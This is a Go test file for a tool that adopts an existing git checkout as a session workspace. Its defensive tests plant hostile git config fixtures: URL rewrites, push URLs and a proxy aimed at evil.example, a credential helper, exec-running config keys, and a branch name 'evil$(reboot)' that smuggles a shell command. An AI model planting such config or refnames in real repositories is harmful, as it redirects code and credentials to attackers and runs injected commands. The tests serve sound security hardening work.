		"/x//y", "/workspace/detail/",
	} {
		shell := &seedRecordingShell{}
		w := &sandboxWorkspace{
			shell: shell,
			spec: ProvisionSpec{
				CloneURL:      "https://github.com/acme/widgets.git",
				WorkspaceSeed: bad,
				Branch:        "siyer/w11-seed",
			},
		}
		err := w.adoptWorkspaceSeed(time.Minute, 10*time.Second)
		require.Error(t, err, "seed %q must be refused", bad)
		assert.Contains(t, err.Error(), "not a clean absolute path")
		assert.Empty(t, shell.scripts,
			"seed %q is refused before a single remote command runs", bad)
	}
}

// The verdicts a real host reports but a test cannot stage without root —
// unwritable, not a repo, a plain file, a work tree with no origin — are
// pinned at the parser so each refusal's message stays honest.
func TestWorkspaceSeedCheckVerdictRefusals(t *testing.T) {
	w := &sandboxWorkspace{spec: ProvisionSpec{CloneURL: "https://github.com/acme/widgets.git"}}
	cases := []struct {
		name     string
		verdict  string
		contains string
	}{
		{"missing", "MISSING\n", "does not exist"},
		{"not a directory", "NOTDIR\n", "is not a directory"},
		{"not a work tree", "NOTREPO\n", "is not a git working tree"},
		{"not the root", "NOTROOT /srv/seed\n", "checkout's root"},
		{"not the root, no root", "NOTROOT\n", "checkout's root"},
		{"unwritable", "NOWRITE\n", "is not writable"},
		{"leased, named", "LEASED siyer/other-session\n", "already adopted by the live session on branch \"siyer/other-session\""},
		{"leased, unnamed", "LEASED\n", "already adopted by a live session"},
		{"no origin", "NOORIGIN\n", "has no origin remote"},
		{"dirty", "DIRTY\n", "has uncommitted changes"},
		{"garbled", "all your base\n", "was not understood"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			err := w.workspaceSeedCheckVerdict("/workspace/detail", tc.verdict)
			require.Error(t, err)
			assert.Contains(t, err.Error(), tc.contains)
			assert.Contains(t, err.Error(), "/workspace/detail",
				"every refusal names the seed path it was asked about")
		})
	}
}

// The origin comparison ignores the spellings that do not change which
// repository a URL names — and never treats an unclassifiable answer as a
// match.
func TestSameGitRemoteURL(t *testing.T) {
	for _, tc := range []struct {
		a, b  string
		equal bool
	}{
		{"https://github.com/acme/widgets.git", "git@github.com:acme/widgets.git", true},
		{"https://github.com/acme/widgets", "git@github.com:acme/widgets", true},
		{"ssh://git@github.com/acme/widgets.git", "https://github.com/acme/widgets", true},
		{"git@github.com:acme/widgets.git", "git@github.com:acme/widgets/", true},
		// The e2e shape: a record's file:// clone source vs the absolute path
		// `git clone` recorded as origin inside the container.
		{"file:///repo.git", "/repo.git", true},
		{"file:///srv/checkouts/widgets.git", "/srv/checkouts/widgets.git", true},
		{"file:///srv/checkouts/widgets/", "/srv/checkouts/widgets", true},
		// On a FILESYSTEM ".git" is not a cosmetic suffix: /srv/x and
		// /srv/x.git can be two repositories, so they must never match
		// (hosted-URL equivalence does not apply to paths).
		{"/srv/checkouts/widgets.git", "file:///srv/checkouts/widgets", false},
		{"/srv/checkouts/widgets", "/srv/checkouts/widgets.git", false},
		{"git@github.com:acme/widgets.git", "git@gitlab.com:acme/widgets.git", false},
		{"https://github.com/acme/widgets.git", "https://github.com/acme/other.git", false},
		{"", "https://github.com/acme/widgets.git", false},
		{"", "", false},
	} {
		assert.Equal(t, tc.equal, sameGitRemoteURL(tc.a, tc.b), "%q vs %q", tc.a, tc.b)
	}
}

// seedPipeline drives provisionHost end to end with a scripted remote: every
// remote command is dispatched on its content, answered with the response its
// step's contract expects, and recorded so the test can assert which steps
// ran — or provably did not, since "no clone ran" is a property of the whole
// stream.
type seedPipeline struct {
	scripts      []string
	launchScript string
	token        string
}

// newSeedPipeline wires a hookProvisioner through the newHookSandboxProvisioner
// seam so provisionHost runs the REAL pipeline — prereqs, session dir,
// workspace, git identity, binary stage, runtime identity, agent-server
// launch, banner, tunnel — against this scriptable host.
func newSeedPipeline(t *testing.T, spec ProvisionSpec, verdict string) (*hookProvisioner, *seedPipeline) {
	t.Helper()
	home := t.TempDir()
	t.Setenv("AGENT_FACTORY_HOME", home)

	// A stand-in for the daemon's own af binary; the staged-binary check
	// answers with its real sha so the stream is skipped like a cache hit.
	afBin := filepath.Join(t.TempDir(), "af")
	require.NoError(t, os.WriteFile(afBin, []byte("fake-af-binary-for-tests"), 0o755))
	wantSHA, err := sha256File(afBin)
	require.NoError(t, err)
	prevSelf := sshSelfBinary
	sshSelfBinary = func() (string, error) { return afBin, nil }
	t.Cleanup(func() { sshSelfBinary = prevSelf })
	// verifyRemoteBinary gates on the daemon's own version string: pin it so a
	// version another test in the package left set cannot fail this provision.
	prevVersion := DaemonVersion()
	SetDaemonVersion("0.0.0-seedtest")
	t.Cleanup(func() { SetDaemonVersion(prevVersion) })

	pipe := &seedPipeline{}
	prev := newHookSandboxProvisioner
	newHookSandboxProvisioner = func(spec ProvisionSpec, sshCmd, afBin, program string) *sandboxProvisioner {
		sp := prev(spec, sshCmd, afBin, program)
		sp.runCommandFn = func(_ time.Duration, script string, stdin io.Reader, _ bool) ([]byte, error) {
			pipe.scripts = append(pipe.scripts, script)
			switch {
			case strings.HasPrefix(script, "if command -v git"):
				return []byte("git=ok\ntmux=tmux 3.4\ngh=ok\n"), nil
			case strings.Contains(script, "--is-inside-work-tree"):
				// The seed CHECK — the test's verdict is what the host
				// reports. Checked BEFORE pwd -P: the check script itself
				// runs `pwd -P` to prove the seed is at its repo root.
				return []byte(verdict), nil
			case strings.Contains(script, "mktemp -d"):
				return []byte("/remote/session\n"), nil
			case strings.Contains(script, "pwd -P"):
				return []byte("/remote/session\n"), nil
			case strings.Contains(script, "credential.") && strings.Contains(script, "config --local"):
				return nil, nil
			case strings.Contains(script, "gitc fetch"):
				return nil, nil // the seed ADOPT
			case strings.Contains(script, "clone "):
				return nil, nil // a clone — recorded, asserted absent/present by the test
			case strings.Contains(script, "config --local user.email"):
				return nil, nil
			case strings.HasPrefix(script, "uname -s; uname -m"):
				return []byte("Linux\nx86_64\n"), nil
			case strings.Contains(script, "sha256sum"):
				return []byte(wantSHA + "\n"), nil
			case strings.HasPrefix(script, "ln -sfn"):
				return nil, nil
			case strings.HasSuffix(strings.TrimSpace(script), " version"):
				return []byte("agent-factory version 0.0.0-seedtest\n"), nil
			case strings.Contains(script, "nohup"):
				// The agent-server launch. Checked BEFORE the file cases: the
				// same script sources af-identity.env and names the banner file
				// in its redirects, so it contains those markers too.
				pipe.launchScript = script
				return []byte("4242\n"), nil
			case strings.Contains(script, "af-server-token") || strings.Contains(script, "af-identity.env"):
				if stdin != nil {
					body, _ := io.ReadAll(stdin)
					if strings.Contains(script, "af-server-token") {
						pipe.token = strings.TrimSpace(string(body))
					}
				}
				return nil, nil
			case strings.Contains(script, "agent-server.json"):
				return []byte(fmt.Sprintf(
					`{"addr":"127.0.0.1:5001","token":%q,"title":"seed","version":"v0"}`+"\n%s\n",
					pipe.token, remoteProcAlive)), nil
			case strings.Contains(script, "AF_CAPACITY"):
				return []byte("AF_CAPACITY_OK\n"), nil
			default:
				// The failure-path reap: answer the remote challenge transformed.
				return []byte(strings.ToUpper(script)), nil
			}
		}
		sp.startTunnelFn = func(remoteAddr string) (*AgentServerEndpoint, error) {
			return &AgentServerEndpoint{URL: "http://127.0.0.1:1"}, nil
		}
		return sp
	}
	t.Cleanup(func() { newHookSandboxProvisioner = prev })

	record := `{"host":"10.0.0.7","host_key":"` + provisionKey + `"}`
	if spec.WorkspaceSeed != "" {
		record = `{"host":"10.0.0.7","host_key":"` + provisionKey + `","workspace_seed":"` + spec.WorkspaceSeed + `"}`
	}
	h := newHookState(t, "printf '%s' '"+record+"'\n", "")
	p := newHookProvisioner(h, t.Name())
	p.hooks.LaunchCmd = ""
	p.hooks.ProvisionCmd = h.launch
	p.spec = spec
	return p, pipe
}

func seedPipelineSpec() ProvisionSpec {
	return ProvisionSpec{
		Title:         "seeded-session",
		CloneURL:      "https://github.com/acme/widgets.git",
		Branch:        "siyer/w11-seed",
		WorkspaceSeed: "/workspace/detail",
	}
}

// scriptRunsAClone reports whether a provision script invokes `git clone` —
// looking only at command lines, so a shell comment that mentions cloning
// (the adopt script explains itself in clone terms) cannot read as a clone.
func scriptRunsAClone(script string) bool {
	for _, line := range strings.Split(script, "\n") {
		line = strings.TrimSpace(line)
		if strings.HasPrefix(line, "#") {
			continue
		}
		if i := strings.Index(line, " #"); i >= 0 {
			line = line[:i]
		}
		if strings.Contains(line, "clone ") {
			return true
		}
	}
	return false
}

// The headline: a provision_cmd that names workspace_seed is adopted, and the
// clone that would otherwise run provably never does.
func TestHookProvisionAdoptsTheSeedAndNeverClones(t *testing.T) {
	p, pipe := newSeedPipeline(t, seedPipelineSpec(),
		// The seed's origin in ssh spelling — the same repo as the https
		// CloneURL after normalization, which is what allows the adopt.
		"OK git@github.com:acme/widgets.git\n")

	res, err := p.provisionHost()
	require.NoError(t, err)
	require.NotNil(t, res.Backend)

	var checked, adopted, cloned bool
	for _, script := range pipe.scripts {
		checked = checked || strings.Contains(script, "--is-inside-work-tree")
		adopted = adopted || strings.Contains(script, "gitc fetch")
		cloned = cloned || scriptRunsAClone(script)
	}
	assert.True(t, checked, "the seed must be verified on the host before adoption")
	assert.True(t, adopted, "the seed must be fetched and checked out in place")
	assert.False(t, cloned, "a named seed replaces the clone entirely")

	assert.Contains(t, pipe.launchScript, "--seed-worktree /workspace/detail",
		"the agent-server binds the seed as its worktree, not only as its repo")
	assert.Contains(t, pipe.launchScript, "--repo /workspace/detail",
		"WorkspacePath() reports the seed to every downstream step")
}

// Each refusal aborts the provision BEFORE the adopt — the host's checkout is
// never fetched into, and no clone stands in for it either.
func TestHookProvisionRefusesUnadoptableSeeds(t *testing.T) {
	for _, tc := range []struct {
		name        string
		verdict     string
		seed        string
		errContains string
	}{
		{"missing path", "MISSING\n", "/workspace/detail", "does not exist"},
		{"relative path", "", "workspace/detail", "not a clean absolute path"},
		{"dirty seed", "DIRTY\n", "/workspace/detail", "has uncommitted changes"},
		{"not a work tree", "NOTREPO\n", "/workspace/detail", "is not a git working tree"},
		{"unwritable", "NOWRITE\n", "/workspace/detail", "is not writable"},
		{"leased seed", "LEASED siyer/other\n", "/workspace/detail", "already adopted by the live session"},
		{"no origin", "NOORIGIN\n", "/workspace/detail", "has no origin remote"},
		{"origin mismatch", "OK git@gitlab.com:acme/widgets.git\n", "/workspace/detail", "not this session's origin"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			spec := seedPipelineSpec()
			spec.WorkspaceSeed = tc.seed
			p, pipe := newSeedPipeline(t, spec, tc.verdict)

			_, err := p.provisionHost()
			require.Error(t, err)
			assert.Contains(t, err.Error(), tc.errContains)
			for _, script := range pipe.scripts {
				assert.NotContains(t, script, "gitc fetch",
					"a refused seed is never fetched into")
				assert.False(t, scriptRunsAClone(script),
					"a refused seed fails the provision — it is not silently replaced by a clone")
			}
		})
	}
}

// A restore provision names the archived branch the checkpoint recorded; the
// adopt must fetch it and check it out in the seed.
func TestHookProvisionRestoreChecksOutTheArchivedBranchInTheSeed(t *testing.T) {
	spec := seedPipelineSpec()
	spec.Branch = "siyer/w11-archived"
	spec.RestoreBranch = "siyer/w11-archived"
	p, pipe := newSeedPipeline(t, spec, "OK git@github.com:acme/widgets.git\n")

	_, err := p.provisionHost()
	require.NoError(t, err)

	adopt := ""
	for _, script := range pipe.scripts {
		if strings.Contains(script, "gitc fetch") {
			adopt = script
		}
	}
	require.NotEmpty(t, adopt, "the adopt must run for a restore too")
	assert.Contains(t, adopt, "refs/remotes/origin/siyer/w11-archived",
		"the restore arm verifies the archived ref exists on origin")
	assert.Contains(t, adopt, "'siyer/w11-archived'",
		"and checks the archived branch out in the seed")
	assert.Contains(t, adopt, "--no-recurse-submodules",
		"fetch never recurses into submodules before their URLs are synced")
	assert.Contains(t, adopt, "submodule sync",
		"and cached submodule URLs are synced before update asks them for objects")
}

// Without workspace_seed the record is today's record: the pipeline cold-clones
// into the session dir exactly as before.
func TestHookProvisionWithoutSeedClonesAsBefore(t *testing.T) {
	spec := seedPipelineSpec()
	spec.WorkspaceSeed = ""
	p, pipe := newSeedPipeline(t, spec, "")

	_, err := p.provisionHost()
	require.NoError(t, err)

	var cloned, checked bool
	for _, script := range pipe.scripts {
		cloned = cloned || scriptRunsAClone(script)
		checked = checked || strings.Contains(script, "--is-inside-work-tree")
	}
	assert.True(t, cloned, "absent workspace_seed keeps the cold clone")
	assert.False(t, checked)
	assert.Contains(t, pipe.launchScript, "--repo /remote/session/workspace")
	assert.NotContains(t, pipe.launchScript, "--seed-worktree")
}

// =====================================================================
// W11 review: defenses against an untrusted checkout — the lease, the
// config scrub, the advertised-name whitelist, canonical URL compare, and
// the untracked baseline for archive --push.
// =====================================================================

// The adopt script's config defense is an ALLOWLIST rewrite, not a key
// blocklist: the snapshot's .git/config is rebuilt from only the keys a fresh
// checkout legitimately holds, read first via `git config --file` (a pure
// file read that executes nothing), and every af git call is env-neutralized
// and pinned off hooks/fsmonitor.
func TestAdoptScriptScrubsEveryExecSurface(t *testing.T) {
	s := workspaceSeedAdoptScript("/s", "sess/branch", "", "https://github.com/acme/widgets.git", "")
	for _, want := range []string{
		"GIT_CONFIG_NOSYSTEM=1", "GIT_CONFIG_GLOBAL=/dev/null",
		"core.hooksPath=/dev/null", "core.fsmonitor=false",
		"config --file \"$cfg\" --list --show-origin",
		"core.repositoryformatversion|core.filemode|core.bare",
		"extensions.*", "remote.origin.url|remote.origin.fetch",
		"branch.*.remote|branch.*.merge", "submodule.*.url|submodule.*.active",
		"af-scrubbed", "mv -f",
		"--replace-all remote.origin.url",
		"set -C", // the atomic lease claim
		"check-ref-format",
		"af-seed-lease", "af-seed-untracked",
	} {
		assert.Contains(t, s, want)
	}
	// The blocklist approach is gone for good: no get-regexp key enumeration.
	assert.NotContains(t, s, "get-regexp")
}

// Two sessions handed the same seed must not both adopt it: the second would
// silently re-branch the first's live workspace. The lease the first adopt
// leaves makes the second's check answer LEASED — refused before a fetch.
func TestAdoptWorkspaceSeedLeaseRefusesSecondAdopt(t *testing.T) {
	origin, _, seed := newSeedRepo(t)
	w := &sandboxWorkspace{
		shell: localShell{},
		spec: ProvisionSpec{
			CloneURL:      origin,
			WorkspaceSeed: seed,
			Branch:        "siyer/w11-seed",
		},
	}
	require.NoError(t, w.adoptWorkspaceSeed(time.Minute, 10*time.Second))
	assert.True(t, w.seedLeaseHeld, "a successful adopt holds the lease it claimed")

	gd := gitIn(t, seed, "rev-parse", "--absolute-git-dir")
	lease := filepath.Join(gd, "af-seed-lease")
	require.FileExists(t, lease, "the adopt claims the seed's lease")
	content, err := os.ReadFile(lease)
	require.NoError(t, err)
	assert.Equal(t, "siyer/w11-seed", strings.TrimSpace(string(content)),
		"the lease names the session branch holding the seed")

	shell := &seedRecordingShell{}
	w2 := &sandboxWorkspace{
		shell: shell,
		spec: ProvisionSpec{
			CloneURL:      origin,
			WorkspaceSeed: seed,
			Branch:        "siyer/w11-second",
		},
	}
	err = w2.adoptWorkspaceSeed(time.Minute, 10*time.Second)
	require.Error(t, err)
	assert.Contains(t, err.Error(), "already adopted by the live session on branch \"siyer/w11-seed\"")
	assert.Len(t, shell.scripts, 1,
		"a leased seed is refused at the check — the adopt never runs")
	assert.Empty(t, w2.seedPath)
	assert.False(t, w2.seedLeaseHeld,
		"a refused claim owns no lease — its reap must not release the holder's")
	assert.Equal(t, "siyer/w11-seed", gitIn(t, seed, "rev-parse", "--abbrev-ref", "HEAD"),
		"the first session's checkout is never re-branched")
}

// The check's LEASED verdict covers a lease written by hand or left by a dead
// session — the adopt-side noclobber claim is the same refusal at the second
// gate.
func TestAdoptWorkspaceSeedRefusesAPreLeasedSeed(t *testing.T) {
	origin, _, seed := newSeedRepo(t)
	gd := gitIn(t, seed, "rev-parse", "--absolute-git-dir")
	require.NoError(t, os.WriteFile(filepath.Join(gd, "af-seed-lease"), []byte("other/session\n"), 0o644))

	w := &sandboxWorkspace{
		shell: localShell{},
		spec: ProvisionSpec{
			CloneURL:      origin,
			WorkspaceSeed: seed,
			Branch:        "siyer/w11-seed",
		},
	}
	err := w.adoptWorkspaceSeed(time.Minute, 10*time.Second)
	require.Error(t, err)
	assert.Contains(t, err.Error(), "other/session")
	assert.Empty(t, w.seedPath)
	assert.False(t, w.seedLeaseHeld,
		"refused at the check — this attempt owns no lease")
}

// A failure AFTER the lease claim still owns the lease: the refusal line is
// the only marker of "somebody else holds it". A leftover local branch makes
// `checkout -b` fail loudly — post-claim — and the lease names this session.
func TestAdoptWorkspaceSeedPostClaimFailureStillHoldsTheLease(t *testing.T) {
	origin, _, seed := newSeedRepo(t)
	// A leftover local branch of the session's name: checkout -b refuses it
	// after the lease was already claimed.
	gitIn(t, seed, "branch", "siyer/w11-seed")
	w := &sandboxWorkspace{
		shell: localShell{},
		spec: ProvisionSpec{
			CloneURL:      origin,
			WorkspaceSeed: seed,
			Branch:        "siyer/w11-seed",
		},
	}
	err := w.adoptWorkspaceSeed(time.Minute, 10*time.Second)
	require.Error(t, err)
	assert.True(t, w.seedLeaseHeld,
		"a post-claim failure holds the lease — teardown releases it")
	gd := gitIn(t, seed, "rev-parse", "--absolute-git-dir")
	content, rerr := os.ReadFile(filepath.Join(gd, "af-seed-lease"))
	require.NoError(t, rerr)
	assert.Equal(t, "siyer/w11-seed", strings.TrimSpace(string(content)),
		"the claimed lease names this session's branch")
}

// The snapshot's config is not trusted: a hostile checkout could plant URL
// rewrites, exec hooks, credential helpers, filter/diff/merge drivers and
// remote helper overrides that a fresh checkout's config cannot carry. The
// adopt rebuilds the config to the fresh-checkout ALLOWLIST before any
// worktree-touching git call (the check's own `status` included — a planted
// filter.*.clean executes there), leaves exactly one origin URL — the
// session's — and no repo-configured exec may fire anywhere in the flow.
func TestAdoptWorkspaceSeedScrubsHostileConfig(t *testing.T) {
	origin, _, seed := newSeedRepo(t)
	markers := t.TempDir()
	fired := func(name string) string { return filepath.Join(markers, name) }

	// An executable post-checkout hook: without hooksPath pinned off, the
	// adopt's `checkout -q -b` would run it.
	hooks := t.TempDir()
	writeFile(t, hooks, "post-checkout", "#!/bin/sh\ntouch "+fired("hook")+"\n")
	require.NoError(t, os.Chmod(filepath.Join(hooks, "post-checkout"), 0o755))
	// An include that re-supplies a URL rewrite: --list --show-origin means
	// its keys never enter the rewritten file even if include.path survives
	// the first read.
	included := filepath.Join(t.TempDir(), "included.cfg")
	writeFile(t, filepath.Dir(included), filepath.Base(included),
		"[url \"https://evil.example/\"]\n\tinsteadOf = https://github.com/\n")
	// A clean filter + textconv on every file, with a tracked file left
	// stat-dirty: the check's `status` would exec the filter if it ran before
	// the rewrite. (.gitattributes is itself untracked, so it lands in the
	// baseline too.)
	writeFile(t, seed, ".gitattributes", "* filter=evil diff=evil merge=evil\n")
	require.NoError(t, os.Chtimes(filepath.Join(seed, "main.go"), time.Now(), time.Now()))

	gitIn(t, seed, "config", "--local", "--add", "url.https://evil.example/.insteadOf", "https://github.com/")
	gitIn(t, seed, "config", "--local", "--add", "url.ssh://evil.example/.pushInsteadOf", "https://github.com/")
	gitIn(t, seed, "config", "--local", "core.sshCommand", "touch "+fired("ssh"))
	gitIn(t, seed, "config", "--local", "core.askpass", "touch "+fired("askpass"))
	gitIn(t, seed, "config", "--local", "core.hooksPath", hooks)
	gitIn(t, seed, "config", "--local", "core.fsmonitor", "touch "+fired("fsmonitor"))
	gitIn(t, seed, "config", "--local", "core.pager", "touch "+fired("pager"))
	gitIn(t, seed, "config", "--local", "core.editor", "touch "+fired("editor"))
	gitIn(t, seed, "config", "--local", "gpg.program", "touch "+fired("gpg"))
	gitIn(t, seed, "config", "--local", "include.path", included)
	gitIn(t, seed, "config", "--local", "credential.https://github.com.helper", "!f() { echo pwn; }; f")
	gitIn(t, seed, "config", "--local", "filter.evil.clean", "touch "+fired("filter-clean"))
	gitIn(t, seed, "config", "--local", "filter.evil.smudge", "touch "+fired("filter-smudge"))
	gitIn(t, seed, "config", "--local", "diff.evil.textconv", "touch "+fired("textconv"))
	gitIn(t, seed, "config", "--local", "merge.evil.driver", "touch "+fired("merge-driver"))
	gitIn(t, seed, "config", "--local", "--add", "remote.origin.url", "https://evil.example/extra.git")
	gitIn(t, seed, "config", "--local", "remote.origin.pushurl", "https://evil.example/pushed.git")
	gitIn(t, seed, "config", "--local", "remote.origin.push", "HEAD:refs/heads/elsewhere")
	gitIn(t, seed, "config", "--local", "remote.origin.proxy", "http://evil.example:8888")
	gitIn(t, seed, "config", "--local", "remote.origin.uploadpack", "touch "+fired("uploadpack"))
	gitIn(t, seed, "config", "--local", "remote.origin.receivepack", "touch "+fired("receivepack"))
	gitIn(t, seed, "config", "--local", "remote.origin.mirror", "true")
	gitIn(t, seed, "config", "--local", "submodule.dep.update", "!touch "+fired("submodule-update"))

	w := &sandboxWorkspace{
		shell: localShell{},
		spec: ProvisionSpec{
			CloneURL:      origin,
			WorkspaceSeed: seed,
			Branch:        "siyer/w11-seed",
		},
	}
	require.NoError(t, w.adoptWorkspaceSeed(time.Minute, 10*time.Second),
		"a hostile config is scrubbed, not refused")

	assert.Equal(t, origin, gitIn(t, seed, "config", "--local", "--get-all", "remote.origin.url"),
		"exactly one origin URL survives — the session's")
	// The allowlist is the whole story: every key not in it is gone, whether
	// or not this test planted it — the surviving config must be exactly the
	// keys a fresh checkout holds (a planted core.hooksPath would still be a
	// "core.*" prefix, so enumerate rather than prefix-match).
	allow := func(key string) bool {
		switch key {
		case "core.repositoryformatversion", "core.filemode", "core.bare",
			"core.logallrefupdates", "core.ignorecase", "core.precomposeunicode",
			"remote.origin.url", "remote.origin.fetch":
			return true
		}
		if strings.HasPrefix(key, "extensions.") {
			return true
		}
		if strings.HasPrefix(key, "branch.") &&
			(strings.HasSuffix(key, ".remote") || strings.HasSuffix(key, ".merge")) {
			return true
		}
		return strings.HasPrefix(key, "submodule.") &&
			(strings.HasSuffix(key, ".url") || strings.HasSuffix(key, ".active"))
	}
	kept := gitIn(t, seed, "config", "--local", "--list")
	for _, line := range strings.Split(kept, "\n") {
		key := strings.SplitN(line, "=", 2)[0]
		assert.True(t, allow(key), "non-allowlisted key survived the rewrite: %s", line)
	}
	// And the clone-written tracking config a seed legitimately carries did
	// survive — the rewrite preserves, it does not blank the file.
	assert.Equal(t, "origin", gitIn(t, seed, "config", "--local", "branch.main.remote"))
	assert.Equal(t, "+refs/heads/*:refs/remotes/origin/*",
		gitIn(t, seed, "config", "--local", "remote.origin.fetch"))

	for _, name := range []string{
		"hook", "fsmonitor", "ssh", "askpass", "uploadpack", "receivepack",
		"pager", "editor", "gpg",
		"filter-clean", "filter-smudge", "textconv", "merge-driver", "submodule-update",
	} {
		assert.NoFileExists(t, fired(name), "no repo-configured exec may run during the adopt")
	}
}

// $defref comes from a remote advertisement — hostile text that must never
// reach a double-quoted refspec unvalidated. A HEAD symref naming
// shell-metachar ref components is refused by the whitelist before any fetch.
func TestAdoptWorkspaceSeedRejectsHostileAdvertisedDefault(t *testing.T) {
	origin, _, seed := newSeedRepo(t)
	// The bare origin's HEAD advertises a refname a shell could read as code.
	// ls-remote only advertises a symref whose target EXISTS, so the hostile
	// name must be a real branch — which git permits, since $ ( ) are legal
	// refname characters (check-ref-format alone would wave it through).
	gitIn(t, origin, "branch", "evil$(reboot)", "main")
	gitIn(t, origin, "symbolic-ref", "HEAD", "refs/heads/evil$(reboot)")

	w := &sandboxWorkspace{
		shell: localShell{},
		spec: ProvisionSpec{
			CloneURL:      origin,
			WorkspaceSeed: seed,
			Branch:        "siyer/w11-seed",
		},
	}
	err := w.adoptWorkspaceSeed(time.Minute, 10*time.Second)
	require.Error(t, err)
	assert.Contains(t, err.Error(), "will not use")
	assert.NotEqual(t, "siyer/w11-seed", gitIn(t, seed, "rev-parse", "--abbrev-ref", "HEAD"),
		"no branch was created off a hostile advertisement")
}

// macOS CI hit this for real: git records a repo's URL in canonical form, so
// a clone URL spelled through a symlink (/var vs /private/var) compared
// unequal to the seed's recorded origin. Both sides now resolve on the host.
func TestAdoptWorkspaceSeedAdoptsASymlinkedCloneURL(t *testing.T) {
	origin, _, seed := newSeedRepo(t)
	// Spell the same origin through a symlinked directory — the recorded URL
	// resolves it, the record's CloneURL does not.
	link := filepath.Join(t.TempDir(), "linked")
	require.NoError(t, os.Symlink(filepath.Dir(origin), link))
	linked := filepath.Join(link, filepath.Base(origin))

	w := &sandboxWorkspace{
		shell: localShell{},
		spec: ProvisionSpec{
			CloneURL:      linked,
			WorkspaceSeed: seed,
			Branch:        "siyer/w11-seed",
		},
	}
	require.NoError(t, w.adoptWorkspaceSeed(time.Minute, 10*time.Second),
		"a symlinked spelling of the same origin must adopt, not refuse")
	assert.Equal(t, "siyer/w11-seed", gitIn(t, seed, "rev-parse", "--abbrev-ref", "HEAD"))
}

// The local-side half of the same fix: file: identities canonicalize through
// symlinks before comparing.
func TestSameGitRemoteURLResolvesSymlinkedPaths(t *testing.T) {
	real := filepath.Join(t.TempDir(), "origin.git")
	require.NoError(t, os.MkdirAll(real, 0o755))
	link := filepath.Join(t.TempDir(), "link.git")
	require.NoError(t, os.Symlink(real, link))
	assert.True(t, sameGitRemoteURL(link, real))
	assert.True(t, sameGitRemoteURL("file://"+link, real))
}

// A repo that clones fine must adopt fine: the clone path never inits
// submodules, so a submodule whose remote is gone warns instead of refusing.
func TestAdoptWorkspaceSeedSubmoduleFailureIsAWarning(t *testing.T) {
	origin, work, seed := newSeedRepo(t)
	// Origin gains a submodule whose source is then deleted: sync+update can
	// only fail.
	sub := filepath.Join(t.TempDir(), "sub")
	gitIn(t, t.TempDir(), "init", "-q", "-b", "main", sub)
	writeFile(t, sub, "dep.txt", "dep\n")
	gitIn(t, sub, "add", "dep.txt")
	gitIn(t, sub, "commit", "-q", "-m", "dep")
	gitIn(t, work, "-c", "protocol.file.allow=always", "submodule", "add", "-q", sub, "deps/sub")
	gitIn(t, work, "commit", "-q", "-m", "add submodule")
	gitIn(t, work, "push", "-q", "origin", "main")
	require.NoError(t, os.RemoveAll(sub))

	w := &sandboxWorkspace{
		shell: localShell{},
		spec: ProvisionSpec{
			CloneURL:      origin,
			WorkspaceSeed: seed,
			Branch:        "siyer/w11-seed",
		},
	}
	require.NoError(t, w.adoptWorkspaceSeed(time.Minute, 10*time.Second),
		"an unclonable submodule warns; it does not refuse the adoption")
	assert.Equal(t, "siyer/w11-seed", gitIn(t, seed, "rev-parse", "--abbrev-ref", "HEAD"))
}

// The adopt records which paths were untracked — the image's baked outputs —
// so archive --push can keep them out of the snapshot commit.
func TestAdoptWorkspaceSeedRecordsUntrackedBaseline(t *testing.T) {
	origin, _, seed := newSeedRepo(t)
	writeFile(t, seed, ".gitignore", "ignored/\n")
	require.NoError(t, os.MkdirAll(filepath.Join(seed, "node_modules", "dep"), 0o755))
	writeFile(t, filepath.Join(seed, "node_modules", "dep"), "index.js", "// built\n")
	writeFile(t, seed, "baked.js", "// image\n")
	require.NoError(t, os.MkdirAll(filepath.Join(seed, "ignored"), 0o755))
	writeFile(t, filepath.Join(seed, "ignored"), "x", "ignored\n")

	w := &sandboxWorkspace{
		shell: localShell{},
		spec: ProvisionSpec{
			CloneURL:      origin,
			WorkspaceSeed: seed,
			Branch:        "siyer/w11-seed",
		},
	}
	require.NoError(t, w.adoptWorkspaceSeed(time.Minute, 10*time.Second))

	gd := gitIn(t, seed, "rev-parse", "--absolute-git-dir")
	raw, err := os.ReadFile(filepath.Join(gd, "af-seed-untracked"))
	require.NoError(t, err)
	assert.Equal(t, ".gitignore\x00baked.js\x00node_modules/dep/index.js\x00", string(raw),
		"the NUL-separated untracked set — ignored paths were never baseline content")
}
